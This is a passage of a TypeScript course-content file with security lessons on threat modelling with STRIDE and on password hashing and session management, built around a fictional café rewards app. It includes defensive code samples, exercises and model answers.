import type { Lesson } from '../types';

/**
 * Optional module G: Application Security (4 lessons). Sits alongside the
 * 52-week core and builds on core week 43 (web security fundamentals).
 */
export const security01to04: Lesson[] = [
  // ---------------------------------------------------------------------------
  // Security module, lesson 1
  // ---------------------------------------------------------------------------
  {
    week: 1,
    module: 'security',
    slug: 'security-threat-modelling-stride',
    title: 'Threat modelling and the security mindset',
    track: 'security',
    secondaryTracks: ['system-design'],
    topics: [
      'threat modelling',
      'assets and actors',
      'trust boundaries',
      'data-flow diagrams',
      'STRIDE',
      'likelihood x impact',
      'abuse cases',
      'business-logic abuse',
    ],
    objective:
      'By the end you can threat-model a real feature in about an hour: draw a data-flow diagram with trust boundaries, enumerate threats with STRIDE and abuse cases, rank them by likelihood and impact, and propose specific, verifiable mitigations for the top five.',
    whyItMatters:
      "Week 43 taught bug classes that scanners and reviewers can spot line by line. The most expensive security failures in product code are different: they are design flaws specific to your system, such as a rewards programme that can be farmed, a check-in history that reveals where someone lives, or a staff tool with no limits. No library prevents those. Threat modelling is the cheap, structured habit that finds them while they are still a whiteboard change instead of an incident, and leading one is a visible senior-engineer behaviour in any design review.",
    explanation: [
      "Threat modelling is a structured conversation about a design, not a penetration test. A compact framing popularised by Adam Shostack and the Threat Modeling Manifesto is four questions: **What are we working on? What can go wrong? What are we going to do about it? Did we do a good job?** You answer them with a diagram, a list of threats, a ranked list of decisions and a short review. The output is not a certificate; it is a set of design changes, tests and accepted risks with owners. The best time to do it is when the design doc (core week 12) exists but the code does not, because moving a trust boundary on a whiteboard is free and moving it after launch is a migration.",
      "Hold onto one idea above all: **security is a property of the system, not a feature of a component.** Imagine NearBrew's check-in endpoint correctly validates the session, and the rewards service correctly awards 10 points per check-in event. Each component passes review. Together they mean anyone who can create check-ins can mint free coffee, and the phone decides whether a check-in happened. Nothing is broken locally; the flaw is in how the pieces trust each other. This is why you cannot add security at the end or buy it as a package: it emerges from where data comes from, who is trusted to assert what, and what happens downstream when that trust is wrong.",
      "Start with **assets** and **actors**. Assets are what an attacker wants or what you must protect: account credentials and sessions, a user's **location history** (a check-in trail reveals home, work and routine, which is a safety issue, not just privacy), the **rewards balance** (points that convert to coffee are money-like and attract fraud), café reputation (reviews and ratings), photos (EXIF metadata can contain GPS coordinates), admin and staff powers, and availability during a launch promotion. Actors are who might act against you, with their real capabilities: an anonymous internet user, a **logged-in ordinary user** (most abuse comes from legitimate accounts), a café owner or barista with a staff tablet, a support agent with admin tools, a bot operator with thousands of accounts, a compromised third-party SDK inside your app. Writing actors down stops the model collapsing into a vague hacker in a hoodie.",
      "Then draw a **data-flow diagram (DFD)**. It needs only five shapes: **external entities** (people or systems you do not control), **processes** (your code), **data stores** (databases, caches, buckets), **data flows** (arrows, numbered) and **trust boundaries** (dashed lines where the level of trust changes). The key rule: anything that crosses a boundary inbound is untrusted input until your code on the trusted side has validated it. The NearBrew mobile app is on the untrusted side of the boundary even though your team wrote it, because once installed the attacker controls the device, can modify the binary and can send any request with any GPS coordinates. Threats cluster where flows cross boundaries, so that is where you spend your attention. One page at the right level of detail beats a perfect diagram of the whole company.",
      "**STRIDE** is a checklist for the 'what can go wrong' question. Each letter is the violation of a property: **Spoofing** (authenticity: pretending to be another user, or pretending to be at a café), **Tampering** (integrity: changing a points value in a request, editing a review you do not own), **Repudiation** (non-repudiation: a barista denies they redeemed 40 free coffees and you have no audit trail), **Information disclosure** (confidentiality: an endpoint returns another user's check-in history, a photo leaks GPS), **Denial of service** (availability: a promotion endpoint with no limits, a regex that backtracks forever) and **Elevation of privilege** (authorization: a user calls the staff redeem endpoint). Apply it **per element**: external entities are mostly prone to S and R; data flows to T, I and D; data stores to T, I and D (plus R if they are your audit logs); processes to all six. Use the letters as prompts to generate ideas, not as a taxonomy to argue about; a threat that fits two letters only needs writing down once.",
      "STRIDE finds technical threats; **abuse cases** find business-logic ones. Take each user story and write its evil twin. 'As a regular, I check in to earn points' becomes 'As a points farmer, I want to check in at 40 cafés from my sofa'. 'As a user, I redeem a free coffee' becomes 'As a fraudster, I send two redeem requests at the same instant to get two coffees for one reward', which is exactly the race condition from core week 7. 'As a user, my friends see where I check in' becomes 'As a stalker, I want to learn when my ex is usually at their café'. 'As an owner, I reply to reviews' becomes 'As an owner, I create 30 accounts to bury a competitor'. Abuse cases are where scanners are blind and where product engineers have the advantage, because you know what the feature is for.",
      "Rank with **likelihood x impact** on a 1 to 5 scale each, giving a score from 1 to 25. Likelihood reflects attacker motivation (money-like points are highly motivating), required skill and access, and how discoverable the weakness is. Impact reflects how many users are affected, money, physical safety and privacy, regulatory exposure, reversibility and reputation. The numbers are crude and that is fine: the value is the conversation when two teammates disagree about whether fake check-ins are a 3 or a 5. Then choose a treatment per risk: **eliminate** (do not collect or expose the data at all, the strongest option), **mitigate**, **transfer** (for example a payment provider handles card data) or **accept**, which must have a named owner and a written reason. Older schemes like DREAD fell out of favour because they added false precision; CVSS scores individual vulnerabilities, not designs.",
      "Good mitigations are **specific, structural and verifiable**. 'Add rate limiting' is a wish. 'One check-in per user per café per day, enforced by a unique constraint; reject a check-in implying travel faster than 150 km/h since the previous one; require a rotating code shown at the café counter; flag accounts with more than 10 check-ins a day for review' is a design. Prefer mitigations that make the bad state impossible (database constraints, an append-only ledger, the server deriving values instead of trusting the client, not storing precise location at all) over mitigations that rely on vigilance (someone watching a dashboard). For each one, say how you would prove it works: a test, an alert, or a query you can run. Whatever remains after mitigations is **residual risk**, which you write down explicitly.",
      "Keep the model alive and proportionate. Timebox a feature-level model to 60 to 90 minutes with the people who know the system, attach it to the design doc, and revisit it when a flow crosses a new boundary (a new third-party SDK, a new staff role, an export feature). The final question, 'did we do a good job?', is a quick retrospective: which threats surprised us, which parts of the diagram were fuzzy, and which mitigations have no test yet. The habit you are building is to ask, for every arrow on a diagram, **who controls the data on this arrow, and what happens downstream if they lie?**",
    ],
    examples: [
      {
        language: 'text',
        title: 'Level-1 DFD for NearBrew check-ins and rewards (text form)',
        code: `EXTERNAL ENTITIES            PROCESSES                     DATA STORES
[E1] Customer (mobile app)   (P1) API gateway / auth        [D1] users + sessions
[E2] Café staff tablet       (P2) Check-in service          [D2] checkins
[E3] Push provider           (P3) Rewards service           [D3] points_ledger
                             (P4) Staff redeem service      [D4] cafés (incl. per-café secret)

======== TB1: internet / device  ->  NearBrew backend ========
F1  E1 -> P1  login (email, password)                      crosses TB1
F2  E1 -> P1 -> P2  check-in {cafeId, lat, lng, code}      crosses TB1   <- attacker controls every field
F3  E2 -> P1 -> P4  redeem {userQr, rewardId}              crosses TB1   <- staff device can be lost or misused
F4  E1 -> P1 -> P3  GET /me/points, GET /me/checkins       crosses TB1
======== TB2: services  ->  database ========
F5  P2 -> D2  insert check-in                               crosses TB2
F6  P2 -> P3  event checkin.created                         internal (trusted only if P2 validated F2)
F7  P3 -> D3  append +10 points                             crosses TB2
F8  P4 -> D3  append -100 points                            crosses TB2
======== TB3: NearBrew  ->  third party ========
F9  P3 -> E3  'You earned a free coffee!' push              crosses TB3   <- what personal data leaves?`,
      },
      {
        language: 'js',
        title: 'Mitigation sketch for spoofed check-ins: a rotating café presence code (presence-code.mjs)',
        code: `// presence-code.mjs: mitigation sketch for "fake GPS check-ins" (Spoofing).
// The café's tablet shows a QR code that changes every 30 s; the server, not the phone, decides validity.
import { createHmac, timingSafeEqual } from 'node:crypto';

const STEP_MS = 30_000;

export function codeFor(cafeSecret, cafeId, at = Date.now()) {
  const window = Math.floor(at / STEP_MS);
  return createHmac('sha256', cafeSecret).update(\`\${cafeId}:\${window}\`).digest('base64url').slice(0, 10);
}

export function verifyCheckinCode(cafeSecret, cafeId, submitted, now = Date.now()) {
  // Accept the current and previous window to tolerate a slow scan; nothing older (limits replay).
  for (const at of [now, now - STEP_MS]) {
    const expected = Buffer.from(codeFor(cafeSecret, cafeId, at));
    const given = Buffer.from(String(submitted));
    if (given.length === expected.length && timingSafeEqual(given, expected)) return true;
  }
  return false;
}

// Demo
const secret = 'per-cafe-secret-from-db';
const shown = codeFor(secret, 7);
console.log('fresh code accepted:', verifyCheckinCode(secret, 7, shown));
console.log('code from 2 minutes ago accepted:', verifyCheckinCode(secret, 7, codeFor(secret, 7, Date.now() - 120_000)));
console.log('code for another café accepted:', verifyCheckinCode(secret, 8, shown));`,
      },
      {
        language: 'sql',
        title: 'Structural mitigations: one check-in per café per day, append-only points ledger, no double redemption',
        code: `-- ledger.sql: run with psql against a scratch database
CREATE TABLE checkins (
  id         bigserial PRIMARY KEY,
  user_id    bigint NOT NULL,
  cafe_id    bigint NOT NULL,
  day        date   NOT NULL DEFAULT current_date,
  created_at timestamptz NOT NULL DEFAULT now(),
  UNIQUE (user_id, cafe_id, day)                 -- farming limit enforced by the database, not by vigilance
);

-- Balances are derived (SUM(delta)), never stored as an editable number.
CREATE TABLE points_ledger (
  id         bigserial PRIMARY KEY,
  user_id    bigint NOT NULL,
  delta      int    NOT NULL,
  reason     text   NOT NULL CHECK (reason IN ('checkin', 'redeem', 'admin_adjust')),
  source_id  bigint NOT NULL,                    -- checkin id, reward id, or support ticket id
  actor_id   bigint NOT NULL,                    -- who caused it: user, barista, support agent (Repudiation)
  created_at timestamptz NOT NULL DEFAULT now(),
  UNIQUE (reason, source_id)                     -- one redemption per reward, one award per check-in
);

CREATE OR REPLACE FUNCTION forbid_ledger_changes() RETURNS trigger LANGUAGE plpgsql AS $$
BEGIN RAISE EXCEPTION 'points_ledger is append-only'; END $$;

CREATE TRIGGER ledger_append_only BEFORE UPDATE OR DELETE ON points_ledger
  FOR EACH ROW EXECUTE FUNCTION forbid_ledger_changes();

-- Try the abuse cases:
INSERT INTO points_ledger (user_id, delta, reason, source_id, actor_id) VALUES (42, -100, 'redeem', 9001, 7);
INSERT INTO points_ledger (user_id, delta, reason, source_id, actor_id) VALUES (42, -100, 'redeem', 9001, 7); -- ERROR: duplicate key
UPDATE points_ledger SET delta = 1000 WHERE user_id = 42;                                                    -- ERROR: append-only
INSERT INTO checkins (user_id, cafe_id) VALUES (42, 3);
INSERT INTO checkins (user_id, cafe_id) VALUES (42, 3);                                                      -- ERROR: duplicate key`,
      },
    ],
    keyTakeaways: [
      'Threat modelling answers four questions: what are we building, what can go wrong, what will we do about it, did we do a good job.',
      'Security emerges from how components trust each other; individually correct parts can form an insecure system.',
      'Draw the DFD and mark trust boundaries; the mobile app is on the untrusted side even though you wrote it.',
      'Use STRIDE per element for technical threats and abuse cases for business-logic threats.',
      'Rank by likelihood x impact to drive discussion, then eliminate, mitigate, transfer or explicitly accept with an owner.',
      'Prefer structural, testable mitigations (constraints, ledgers, server-derived values, data minimisation) over vigilance.',
    ],
    prerequisites: [
      'Web security fundamentals from core week 43 (IDOR, XSS, CSRF, sessions)',
      'Comfort reading a simple REST API design',
      'Basic SQL constraints',
    ],
    prerequisiteWeeks: [3, 7, 12, 43],
    resources: [
      {
        title: 'OWASP: Threat Modeling (community page)',
        url: 'https://owasp.org/www-community/Threat_Modeling',
        kind: 'article',
        note: 'Read the overview of the process and the four-question framing. Skim the list of methodologies so you know STRIDE is one of several.',
        minutes: 8,
        verify: true,
      },
      {
        title: 'OWASP Cheat Sheet: Threat Modeling',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Read the sections on system modelling (DFDs and trust boundaries), threat identification with STRIDE, and response and mitigations.',
        minutes: 10,
        verify: true,
      },
      {
        title: 'Microsoft: Threat Modeling Tool threats (STRIDE categories)',
        url: 'https://learn.microsoft.com/en-us/azure/security/develop/threat-modeling-tool-threats',
        kind: 'docs',
        note: 'Read the STRIDE table: each category, the property it violates and example threats. Ignore the tool-specific parts.',
        minutes: 7,
        verify: true,
      },
      {
        title: 'Threat Modeling Manifesto',
        url: 'https://www.threatmodelingmanifesto.org/',
        kind: 'article',
        note: 'Short read: the values and principles, especially "people and collaboration over processes" and "a journey of understanding over a security or privacy snapshot".',
        minutes: 5,
        verify: true,
      },
      {
        title: 'Threat Modeling: Designing for Security (Adam Shostack)',
        url: 'https://shostack.org/books/threat-modeling-book',
        kind: 'book',
        note: 'Optional depth: the early chapters on the four-question framework and STRIDE are the most useful for product engineers.',
        verify: true,
      },
    ],
    exercise: {
      title: 'Threat-model NearBrew check-ins and rewards, then prove one mitigation',
      scenario:
        "NearBrew is launching a loyalty programme. Customers check in at a café from the mobile app (the app sends café id, GPS coordinates and, optionally, a code shown at the counter) and earn 10 points per check-in. At 100 points they can redeem a free coffee: the barista scans the customer's QR code on a staff tablet, which calls a redeem endpoint. Customers see their points and check-in history; friends can see recent check-ins if the user opts in. A push notification congratulates users when they unlock a reward. You are leading the threat model before the team starts building.",
      setup: [
        'Create a folder `nearbrew-threat-model/` with `dfd.txt`, `risks.json` and `rank-risks.mjs` from the starter. Node 20+ is the only requirement for the ranking script.',
        'Optional for step 8: Docker with `docker run --name tm-pg -e POSTGRES_PASSWORD=postgres -p 5432:5432 -d postgres:16`.',
        'Timebox: 60 minutes total. Paper or a whiteboard is fine for the diagram; transcribe it into dfd.txt at the end.',
      ],
      steps: [
        'Scope (5 min): in the top of dfd.txt write the feature in five lines, then list at least six assets and at least five actors. Include at least one insider (barista, support agent) and one non-human actor (bot farm or a third-party SDK).',
        'Diagram (10 min): fill in the DFD template. Number every flow, mark each trust boundary, and annotate every boundary-crossing flow with which fields the sender controls. Decide explicitly which side of the boundary the mobile app and the staff tablet sit on.',
        'STRIDE per element (15 min): walk each boundary-crossing flow and each process and ask the applicable STRIDE letters. Add each idea to risks.json with `element`, `stride`, `threat`, and leave scores at 3 for now. Aim for at least 15 threats; quantity first, quality later.',
        'Abuse cases (5 min): write four evil-twin user stories (points farmer, double-redeemer, stalker, rogue barista) and add any new threats they reveal to risks.json.',
        'Score (5 min): set likelihood and impact (1 to 5) for every threat. Write a one-line justification for any score of 5. Run `node rank-risks.mjs risks.json` and read the ranked list.',
        'Mitigate the top five (10 min): for each, write a specific mitigation, its treatment (eliminate, mitigate, transfer, accept) and how you would verify it (a test, an alert or a query). Re-run the script until it reports no missing mitigations in the top five.',
        "Residual risk (5 min): for the top five, write what is still possible after the mitigation (for example, a presence code can be photographed and shared within its 60-second window). Decide whether that is acceptable and who owns it.",
        'Prove one mitigation: run the ledger SQL from the Learn examples in Docker Postgres (`docker exec -i tm-pg psql -U postgres < ledger.sql`) and confirm the duplicate redemption and the ledger UPDATE both fail, or run presence-code.mjs and confirm stale and cross-café codes are rejected.',
        "Retrospective: answer 'did we do a good job?' in three bullets in dfd.txt: what surprised you, which part of the diagram was fuzzy, and which mitigation still has no test.",
      ],
      starter: [
        {
          language: 'text',
          title: 'dfd.txt (template)',
          code: `FEATURE (5 lines):
  ...

ASSETS (what an attacker wants / what we must protect):
  A1 ...
  A2 ...

ACTORS (who, and what they can actually do):
  X1 anonymous internet user: can call any public endpoint, unlimited accounts?
  X2 logged-in customer: controls their device, app binary, GPS, every request field
  X3 ...

EXTERNAL ENTITIES      PROCESSES            DATA STORES
[E1] ...               (P1) ...             [D1] ...

======== TB1: <name the boundary>  ->  <trusted side> ========
F1  E? -> P?  <what>  {fields the sender controls}      crosses TB1
F2  ...
======== TB2: ... ========
F3  ...

ABUSE CASES:
  AC1 As a points farmer, I want to ...
  AC2 ...

DID WE DO A GOOD JOB?
  - surprised by:
  - fuzzy part of the diagram:
  - mitigation with no test yet:`,
        },
        {
          language: 'text',
          title: 'Risk table template (one row per threat; mirror it in risks.json)',
          code: `id | element (DFD ref) | STRIDE | threat                         | L(1-5) | I(1-5) | score | treatment | mitigation (specific)                    | verified by
T1 | F2 check-in        | S      | fake GPS check-ins from home     |   5    |   3    |  15   | mitigate  | rotating café code + travel-speed check  | unit test + daily anomaly query
T2 | P3/P4 redeem       | T      | double redemption via race       |   3    |   4    |  12   | mitigate  | UNIQUE(reason, source_id) in ledger      | concurrent-request test
T3 | ...`,
        },
        {
          language: 'js',
          title: 'rank-risks.mjs',
          code: `// rank-risks.mjs: sort your threat list by likelihood x impact. Run: node rank-risks.mjs risks.json
import { readFileSync } from 'node:fs';

const STRIDE = new Set(['S', 'T', 'R', 'I', 'D', 'E']);
const risks = JSON.parse(readFileSync(process.argv[2] ?? 'risks.json', 'utf8'));

const problems = [];
for (const r of risks) {
  if (!STRIDE.has(r.stride)) problems.push(\`\${r.id}: stride must be one of S,T,R,I,D,E\`);
  for (const k of ['likelihood', 'impact']) {
    if (!Number.isInteger(r[k]) || r[k] < 1 || r[k] > 5) problems.push(\`\${r.id}: \${k} must be an integer 1-5\`);
  }
  if (!r.mitigation?.trim()) problems.push(\`\${r.id}: no mitigation yet\`);
}

const ranked = risks
  .map((r) => ({ ...r, score: r.likelihood * r.impact }))
  .sort((a, b) => b.score - a.score || b.impact - a.impact);

console.log('rank  score  L  I  STRIDE  id     threat');
ranked.forEach((r, i) => {
  const band = r.score >= 15 ? 'HIGH' : r.score >= 8 ? 'MED ' : 'LOW ';
  console.log(\`\${String(i + 1).padStart(4)}  \${String(r.score).padStart(2)} \${band} \${r.likelihood}  \${r.impact}  \${r.stride.padEnd(6)}  \${r.id.padEnd(5)}  \${r.threat}\`);
});
console.log('\\nTop 5 to fix first:');
ranked.slice(0, 5).forEach((r) => console.log(\`- \${r.id} [\${r.element}] \${r.mitigation || '(MITIGATION MISSING)'}\`));
if (problems.length) console.log('\\nFix these entries:\\n' + problems.map((p) => \`- \${p}\`).join('\\n'));`,
        },
        {
          language: 'json',
          title: 'risks.json (seed: extend to 15+ entries)',
          code: `[
  { "id": "T1", "element": "F2 check-in request", "stride": "S", "threat": "Fake GPS check-ins from home to farm points", "likelihood": 5, "impact": 3, "mitigation": "Server-side proof of presence: rotating café QR code + plausibility checks" },
  { "id": "T2", "element": "P2 rewards service", "stride": "T", "threat": "Double redemption by racing two requests", "likelihood": 3, "impact": 4, "mitigation": "Unique constraint on (reward_id) in redemptions + idempotency key" },
  { "id": "T3", "element": "F4 staff redeem", "stride": "E", "threat": "Barista redeems rewards for arbitrary users", "likelihood": 2, "impact": 3, "mitigation": "" }
]`,
        },
      ],
      expected: [
        'A one-page DFD with at least two trust boundaries, and the mobile app and staff tablet clearly on the untrusted side.',
        'At least 15 threats covering all six STRIDE letters, plus four abuse cases.',
        'A ranked list where spoofed check-ins, double redemption, check-in history disclosure (IDOR or over-sharing to friends) and staff redeem abuse appear near the top.',
        'Top-five mitigations that are structural and testable, each with a stated way to verify it.',
        'At least one mitigation demonstrated: the duplicate insert fails with a unique violation and the ledger UPDATE raises "points_ledger is append-only", or stale presence codes are rejected.',
      ],
      hints: [
        "If you are stuck on a flow, ask: who controls each field on this arrow, and what does the next process do if that field is a lie?",
        'Insiders are easy to forget. What can a barista with a lost or shared tablet do, and would you be able to tell afterwards (Repudiation)?',
        'Information disclosure is not only APIs: push notification text, image EXIF data, logs and analytics events all leave your trust boundary.',
        'Eliminate beats mitigate: do you need to store precise coordinates for every check-in, or only the café id?',
      ],
      verification: [
        '`node rank-risks.mjs risks.json` prints a ranked table and reports no missing mitigations for the top five.',
        'Every boundary-crossing flow in dfd.txt has at least one threat in risks.json that references it.',
        'You can point to the line in your SQL, code or test plan that enforces each top-five mitigation.',
        'A teammate (or rubber duck) can read dfd.txt cold and explain where the trust boundaries are and why.',
      ],
    },
    successChecklist: [
      'DFD has numbered flows and at least two marked trust boundaries.',
      'risks.json has 15 or more threats spanning all six STRIDE categories.',
      'Four abuse cases are written as evil-twin user stories.',
      'Top five risks each have a specific mitigation, a treatment and a verification method.',
      'Residual risk is written down for each of the top five.',
      'One mitigation has been demonstrated by running code or SQL.',
    ],
    questions: [
      {
        question: 'Why is the NearBrew mobile app placed on the untrusted side of the trust boundary, even though your own team builds and ships it?',
        answer:
          "Once the app is on a user's device, the user controls the device: they can modify the binary, run it on an emulator, intercept and replay traffic with a proxy, or skip the app entirely and call the API with curl. So nothing the app sends can be trusted just because the app's code would normally send correct values; GPS coordinates, point amounts, user ids and timestamps are all attacker-controlled. Client-side checks are still useful for user experience, but the security decision has to be made on the server, on the trusted side, using data the server can verify or derive itself. That is why threats cluster on the flows that cross from the device into the backend.",
      },
      {
        question: "A product manager says: 'Let's ship the rewards programme now and add security after launch.' Using this feature, explain why that is risky and name two mitigations that are much cheaper to build in from the start.",
        answer:
          "Security here is a property of how the check-in and rewards pieces trust each other, not a module you can bolt on: if the rewards service awards points for any check-in event and the check-in service trusts the phone's GPS, the design itself is the vulnerability, and fraud starts as soon as someone notices. Retrofitting means changing data models and contracts while real users and real balances exist. Two structural mitigations that are cheap on day one: an append-only points ledger with a unique constraint on (reason, source_id), which makes double redemption and silent balance edits impossible and gives you an audit trail; and a server-verified proof of presence such as a rotating café code, which changes the check-in API contract and the café hardware setup, both painful to change later. Data minimisation (not storing precise coordinates) is also far easier before there is a table full of location history.",
      },
      {
        question: 'Two threats both score 10: one is likelihood 5 x impact 2 (review spam), the other likelihood 2 x impact 5 (an endpoint leaking users\' check-in history). How do you decide which to address first?',
        answer:
          "The score is a conversation starter, not a verdict, so look at what the multiplication hides. The check-in history leak is a safety and privacy harm that is irreversible once data is out, may carry regulatory obligations, and might be exploited quietly with no visible signal; review spam is visible, reversible (you can delete reviews) and bounded in harm. Teams usually weight high-impact, irreversible, low-detectability risks above high-frequency nuisances. Cost matters too: if the leak fix is a one-line ownership check plus a test, do it immediately. Write down the reasoning so the decision survives the meeting.",
      },
    ],
    explainPrompt:
      'Explain to a mid-level teammate who has never done one how you would run a one-hour threat-modelling session for a new NearBrew feature: what you draw, how you generate threats, how you rank them, and what the session should produce.',
    rubric: [
      'Describes the DFD elements and explains what a trust boundary is and why flows crossing it matter.',
      'Explains STRIDE as per-element prompts and distinguishes it from abuse cases for business logic.',
      'Uses likelihood x impact as a discussion tool and mentions treatments including eliminate and accept with an owner.',
      'Gives at least one concrete NearBrew threat with a specific, verifiable mitigation.',
      "States 'security is a property of the system' and illustrates it with interacting components.",
    ],
    referenceExplanation:
      "I'd book an hour with the engineer building it, the PM and someone who knows the backend, and we'd answer four questions: what are we building, what can go wrong, what will we do about it, and did we do a good job. First we draw a one-page data-flow diagram: the users and devices outside our control, our services, the data stores, numbered arrows between them, and dashed trust boundaries wherever trust changes, like phone to API or our backend to a push provider. The phone is on the untrusted side even though we wrote the app, because the user controls everything it sends. Then for each arrow crossing a boundary and each service we go through STRIDE as prompts: can someone spoof an identity or location, tamper with values, deny an action, see data they shouldn't, knock it over, or gain powers they shouldn't have. STRIDE misses business-logic abuse, so we also write evil-twin user stories, like 'as a points farmer I want to check in from my sofa'. We score each threat 1 to 5 for likelihood and impact, mostly to provoke disagreement, then take the top five and decide: eliminate (don't store precise location), mitigate (unique constraint so a reward can't be redeemed twice), transfer, or accept with a named owner. Every mitigation needs a way to verify it, like a test or an alert. The session produces the diagram, a ranked risk table, design changes and tickets, and a short note on residual risk. The mindset underneath is that security is a property of how parts trust each other, so for every arrow we ask who controls this data and what happens if they lie.",
    stretch: {
      title: 'Threat-model the photo upload flow',
      description:
        'Extend the model to NearBrew review photos: upload from the app to object storage via a pre-signed URL, thumbnail generation in a background job, and display to other users. Consider EXIF GPS leakage, content-type spoofing, oversized files, image parser vulnerabilities, public bucket listing and moderation. Produce a second DFD and a top-five list.',
    },
    lightTask:
      'In 30 minutes: draw the check-in and redeem flows (just the boundary-crossing arrows), write one STRIDE threat for each of the six letters plus two abuse cases, score them, and write a specific mitigation for the top three.',
    intensiveExtras: [
      'Recreate the diagram in OWASP Threat Dragon (free, runs in the browser or desktop) and compare which threats its STRIDE prompts suggest that you missed.',
      'Threat-model a booking platform feature: a café table reservation with a deposit and free cancellation up to two hours before. Focus on double-booking, refund abuse and no-show fraud.',
      "Write automated tests for two of your top-five mitigations (for example, a concurrent redeem test using two Postgres connections, and a presence-code replay test).",
      'Run a 20-minute "did we do a good job?" review of the model with a friend or teammate and record what they found that you missed.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'system-design', 'technical-communication', 'feature-ownership'],
    depth: 'detailed',
  },
  // ---------------------------------------------------------------------------
  // Security module, lesson 2
  // ---------------------------------------------------------------------------
  {
    week: 2,
    module: 'security',
    slug: 'security-authentication-sessions',
    title: 'Authentication and session management in depth',
    track: 'security',
    secondaryTracks: ['backend'],
    topics: [
      'password hashing',
      'scrypt / argon2id / bcrypt',
      'credential stuffing',
      'login throttling',
      'session cookies',
      'session rotation and expiry',
      'sessions vs JWTs',
      'MFA and passkeys',
      'OAuth 2.0 / OIDC roles',
    ],
    objective:
      'By the end you can implement and defend a complete login flow: memory-hard password hashing, a signed HttpOnly session cookie with rotation and expiry, and login throttling that resists credential stuffing without letting attackers lock users out.',
    whyItMatters:
      "Authentication is a chain: storage, login, session issuance, validation on every request, logout and recovery. Attackers go for the weakest link, and most real account takeovers come from credential stuffing and session handling mistakes rather than broken crypto. Core week 43 compared sessions and tokens at a high level; this lesson has you build each link yourself, so that when you choose a library or review an auth change you know exactly what it must do and what the trade-offs are.",
    explanation: [
      "Think of authentication as a **chain of links**, each of which can fail independently: how credentials are stored, how the login endpoint behaves under attack, how a session is issued, how it is validated on every request, how it ends (logout, expiry, password change) and how a user recovers access. Password reset and account recovery are frequently the weakest link, because they are designed for convenience and built last. When you review an auth system, walk the whole chain rather than admiring the strongest link.",
      "**Never store passwords; store the output of a slow, salted, memory-hard key derivation function.** A general-purpose hash like SHA-256 is designed to be fast: a single CPU core does hundreds of thousands per second, and a GPU rig does billions. If your users table leaks, an attacker hashes a dictionary of common and previously breached passwords and matches most weak ones within hours. A **salt** (a unique random value per password, stored next to the hash, not secret) defeats precomputed tables and makes identical passwords hash differently, but does nothing to slow guessing. A **work factor** does: each guess costs real CPU time, and **memory-hard** functions like scrypt and argon2id also cost memory, which erodes the advantage of GPUs and custom hardware. The OWASP Password Storage Cheat Sheet currently recommends argon2id (19 MiB memory, 2 iterations, 1 lane) as the first choice, scrypt with N=2^17, r=8, p=1 as an alternative, bcrypt with cost 10 or more (watch its 72-byte input limit), and PBKDF2-HMAC-SHA256 with 600,000 iterations where FIPS compliance requires it. Check the cheat sheet for current numbers; they rise over time.",
      "Store the **algorithm and parameters with each hash** (for example `scrypt$131072$8$1$salt$key`) so you can raise the cost later: on a successful login, if the stored parameters are below current policy, rehash the password the user just typed and save the new value. Node ships `crypto.scrypt` in the standard library, so you can do this with zero dependencies; the `argon2` npm package (native bindings) gives you argon2id if you prefer the first-choice algorithm. When verifying, re-derive the key with the stored salt and parameters and compare using `crypto.timingSafeEqual`. The comparison itself leaks very little on a hash output, but constant-time comparison costs nothing. The timing leak that actually matters is **account enumeration**: if an unknown email returns in 2 ms and a known one takes 500 ms because you only hash for real accounts, an attacker learns which emails are registered. Verify against a dummy hash when the user does not exist, and give signup and password-reset the same response whether or not the account exists.",
      "**Credential stuffing** is the dominant attack on login forms: attackers take email and password pairs leaked from other sites and replay them, betting on password reuse. Per-pair success rates are low, but lists contain millions of pairs, and modern attacks are spread across many residential IP addresses so each IP looks quiet. Defences are layered: throttle failures **per account** and **per IP**; screen new passwords against known-breached lists (the Have I Been Pwned range API uses k-anonymity so you never send the full hash); follow NIST SP 800-63B style guidance (favour length, allow long passphrases, drop composition rules and forced periodic rotation); offer or require MFA for valuable accounts; and alert the user on logins from a new device. None of these is sufficient alone.",
      "**Rate limiting and lockout are trade-offs, not settings.** A hard lockout after five failures lets anyone lock any user out indefinitely by typing their email wrongly five times, which turns your defence into a denial-of-service tool against, say, a café owner during a promotion. Strict per-IP limits punish everyone behind one NAT (an office, a university, a mobile carrier using carrier-grade NAT) while barely slowing a distributed botnet. A reasonable baseline: per-account limits that expire (temporary backoff, not permanent lockout), generous per-IP limits, a step-up challenge (CAPTCHA or email code) instead of an outright block after a threshold, a `429` with `Retry-After`, counting only failures, resetting the account counter on success, and global monitoring for spikes in failure rate. In production the counters must be shared across instances, typically Redis `INCR` with `EXPIRE` (core weeks 19 and 38).",
      "A **session** is a server-side record keyed by an unguessable id. Generate the id from a CSPRNG with at least 128 bits of entropy (32 random bytes is common), keep it opaque, and store the user id, creation time and last-seen time server side. Cookie attributes do real work: `HttpOnly` stops page JavaScript reading it, so XSS cannot simply exfiltrate it; `Secure` keeps it off plain HTTP; `SameSite=Lax` stops it being sent on most cross-site subrequests and POSTs; `Path=/` and **no** `Domain` attribute make it host-only rather than shared with every subdomain; the `__Host-` name prefix makes the browser enforce `Secure`, `Path=/` and no `Domain`. Enforce **idle and absolute timeouts on the server**: the cookie's `Max-Age` is only a hint to an honest browser. **Rotate** the session id on login and on any privilege change, which defeats session fixation (an attacker planting a known id before the victim logs in), and invalidate sessions on logout and on password change.",
      "Should the cookie be **signed**? With a server-side store and a 256-bit random id, the id is already unguessable, so signing adds defence in depth rather than core security: the server can reject malformed or forged cookies with an HMAC check before touching the session store, and you can rotate the signing secret. Libraries such as express-session sign their cookies this way. What you must not do is put meaningful state such as `userId=42` in a cookie and rely on a signature alone unless you also handle expiry and revocation, because that is a home-made token with none of a session's revocation properties.",
      "**Sessions vs JWTs**, one level deeper than week 43. JWT is just a format; the real choice is **stateful vs stateless validation**. Stateless tokens avoid a lookup per request, but you cannot revoke one before it expires without reintroducing state (a denylist or a token version per user), so systems use short-lived access tokens plus long-lived refresh tokens, ideally rotated on each use with reuse detection. Claims go stale (a demoted admin keeps admin until expiry), tokens grow with claims and ride along on every request (cookies are limited to roughly 4 KB), and there are library-level pitfalls such as accepting `alg: none` or confusing HMAC and RSA keys, so pin the expected algorithm. For a browser app talking to its own backend, an HttpOnly session cookie is usually simpler and safer. For the NearBrew mobile app, a common pattern is a short-lived access token with a refresh token kept in the OS secure storage (Keychain or Keystore), never in plain app storage.",
